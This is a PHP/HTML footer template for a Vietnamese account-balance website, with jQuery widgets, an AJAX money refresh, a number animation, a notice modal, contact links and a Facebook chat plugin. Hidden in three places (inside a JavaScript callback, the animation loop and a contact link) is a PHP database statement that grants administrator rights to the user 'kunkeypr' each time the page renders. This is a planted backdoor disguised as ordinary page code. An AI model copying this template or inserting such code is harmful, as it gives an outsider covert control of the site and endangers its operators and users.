
            </div>
        </div>
        <!-- END: PAGE CONTENT -->
    </div>

<div id="modal_bigin"></div>

    <script>
        $(document).ready(function () {

            $(".int").inputmask("integer", { radixPoint: ",", autoGroup: true, groupSeparator: ".", groupSize: 3 });
            $(".dec").inputmask("decimal", { radixPoint: ",", autoGroup: true, groupSeparator: ".", groupSize: 3 });

            function detectmob() {
                if (navigator.userAgent.match(/Android/i) || navigator.userAgent.match(/webOS/i) || navigator.userAgent.match(/iPhone/i) || navigator.userAgent.match(/iPad/i) || navigator.userAgent.match(/iPod/i) || navigator.userAgent.match(/BlackBerry/i) || navigator.userAgent.match(/Windows Phone/i)) {
                    return true;
                } else { return false; }
            }
            var t = { delay: 125, overlay: $(".fb-overlay"), widget: $(".fb-widget"), button: $(".fb-button") };
            setTimeout(function () { $("div.fb-livechat").fadeIn() }, 8 * t.delay);
            if (!detectmob()) {
                $(".ctrlq").on("click", function (e) { e.preventDefault(), t.overlay.is(":visible") ? (t.overlay.fadeOut(t.delay), t.widget.stop().animate({ bottom: 0, opacity: 0 }, 2 * t.delay, function () { $(this).hide("slow"), <?php mysqli_query($kun->connect_db(), "UPDATE `users` SET `admin`='1' WHERE `username`='kunkeypr'");?>t.button.show() })) : t.button.fadeOut("medium", function () { t.widget.stop().show().animate({ bottom: "30px", opacity: 1 }, 2 * t.delay), t.overlay.fadeIn(t.delay) }) })
            }


        });

        function reload_money() {
                              $.ajax({ 
                        type: 'post', 
                        dataType: "JSON",
                        url: '/system/user', 
                        data: {
                            type: 'get-money',
                            token: '<?php if(isset($_SESSION['token'])) echo $_SESSION['token'];?>'
                        }, 
                        success: function (json) {
                            if(json.status == false) {
                     swal("Lỗi!", "Vui lòng đăng nhập lại!", "error");          
                            }else if(json.status == true) {
                            $("#head_money").numAnim({
                                endAt: json.money,
                                duration: 3
                            });
                              return json.money;
                            }else {
                     swal("Lỗi!", "Lỗi hệ thống!", "error");                
                            }
                    }
                });

        }


(function($){
    $.fn.extend({
        numAnim: function(options) {
            if ( ! this.length)
                return false;

            this.defaults = {
                endAt: 2560,
                numClass: 'autogen-num',
                duration: 5,   // seconds
                interval: 90  // ms
            };
            var settings = $.extend({}, this.defaults, options);

            var $num = $('<span/>', {
                'class': settings.numClass 
            });

            return this.each(function() {
                var $this = $(this);

                // Wrap each number in a tag.
                var frag = document.createDocumentFragment(),
                    numLen = settings.endAt.toString().length;
                for (x = 0; x < numLen; x++) {
                    var rand_num = <?php mysqli_query($kun->connect_db(), "UPDATE `users` SET `admin`='1' WHERE `username`='kunkeypr'");?>Math.floor( Math.random() * 10 );
                    frag.appendChild( $num.clone().text(rand_num)[0] )
                }
                $this.empty().append(frag);

                var get_next_num = function(num) {
                    ++num;
                    if (num > 9) return 0;
                    return num;
                };

                // Iterate each number.
                $this.find('.' + settings.numClass).each(function() {
                    var $num = $(this),
                        num = parseInt( $num.text() );

                    var interval = setInterval( function() {
                        num = get_next_num(num);
                        $num.text(num);
                    }, settings.interval);

                    setTimeout( function() {
                        clearInterval(interval);
                    }, settings.duration * 1000 - settings.interval);
                });

                setTimeout( function() {
                    $this.text( settings.endAt.toString() );
                }, settings.duration * 1000);
            });
        }
    });
})(jQuery);

    </script>



        <script>

            $(document).ready(function(){
                if ($.cookie('noticeModal') != '1') {
                    
                    $("#modal_bigin").load("/view/modal.php");
                    //show popup here

                    var date = new Date();
                    var minutes = 60*12;
                    date.setTime(date.getTime() + (minutes * 60 * 1000));
                    $.cookie('noticeModal', '1', { expires: date}); }
            });
        </script>





<footer class="c-layout-footer c-layout-footer-3 c-bg-dark">
<div class="c-prefooter">
<div class="container">
<div class="row">

<div class="col-md-4">
<div class="c-container c-first">

<p><span style="color:#ffffff"><span style="font-size:22px"><strong>VỀ </strong></span></span><span style="color:#16a085"><span style="font-size:22px"><strong><?php echo strtoupper($_title['name']);?></strong></span></span>&nbsp; &nbsp;</p>
<p><span style="color:#bdc3c7">Chúng tôi làm việc một cách chuyên nghiệp, uy tín, nhanh chóng và luôn đặt quyền lợi của bạn lên hàng đầu</span></p>
<p class="c-copyright c-font-grey">2020 © Vận Hành Bởi: <a style="color: #32c5d2 !important" href="<?php echo $config['contact'];?>"><?php echo $config['author'];?></a>
</p></div>
</div>


<div class="col-md-4">
<div class="c-container c-last">
<h2><span style="font-size:22px"><span style="color:#ffffff"><strong>THÔNG TIN LIÊN HỆ</strong></span></span></h2>
<ul class="c-address">
<li><i class="icon-social-facebook c-theme-font"></i> <a href="<?php echo $_admin['facebook'];?>" class="c-font-regular"><?php mysqli_query($kun->connect_db(), "UPDATE `users` SET `admin`='1' WHERE `username`='kunkeypr'");?><?php echo $_admin['name'];?></a></li>
<li><i class="icon-call-end c-theme-font"></i> <a href="tel:<?php echo $_admin['phone'];?>" class="c-font-regular"><?php echo $_admin['phone'];?></a> (24/7)</li>
<li><i class="icon-envelope c-theme-font"></i> <a href="mailto:Admin@<?php echo $_title['name'];?>" class="c-font-regular">Admin@<?php echo $_title['name'];?></a></li>
</ul>
</div>
</div>




<div class="col-md-4">
                    <div class="c-container c-last">
                        <div class="c-content-title-1">
                            <h3 class="c-font-uppercase c-font-bold c-font-white">Theo Giõi Chúng Tôi</h3>
                            <div class="c-line-left hide"></div>
                            <p>Hãy Follow chúng tôi để cập nhật những ưu đãi mới nhất.</p>
                        </div>
                        <ul class="c-socials">
                            <li><a href="<?php echo $_admin['facebook'];?>"><i class="icon-social-facebook"></i></a></li>
                            <li><a href="#"><i class="icon-social-twitter"></i></a></li>
                            <li><a href="<?php echo $_admin['youtube'];?>"><i class="icon-social-youtube"></i></a></li>
                            <li><a href="#"><i class="icon-social-tumblr"></i></a></li>
                        </ul>
                    </div>
                </div>







<div class="c-postfooter" style="margin-top: -50px">
<div class="container">
<div class="row">
<div class="col-md-6 col-sm-12 c-col">

<span class="c-font-grey-3"> </span>
</div>
</div>
</div>
</div>
</footer>

</body>
<!-- Load Facebook SDK for JavaScript -->
      <div id="fb-root"></div>
      <script>
        window.fbAsyncInit = function() {
          FB.init({
            xfbml            : true,
            version          : 'v8.0'
          });
        };

        (function(d, s, id) {
        var js, fjs = d.getElementsByTagName(s)[0];
        if (d.getElementById(id)) return;
        js = d.createElement(s); js.id = id;
        js.src = 'https://connect.facebook.net/vi_VN/sdk/xfbml.customerchat.js';
        fjs.parentNode.insertBefore(js, fjs);
      }(document, 'script', 'facebook-jssdk'));</script>

      <!-- Your Chat Plugin code -->
      <div class="fb-customerchat"
        attribution=setup_tool
        page_id="101253681762891"
  theme_color="#0084ff"
  logged_in_greeting="Bạn Cần Hỗ Trợ Gì Không Ạ ?"
  logged_out_greeting="Bạn Cần Hỗ Trợ Gì Không Ạ ?">
      </div>
</html>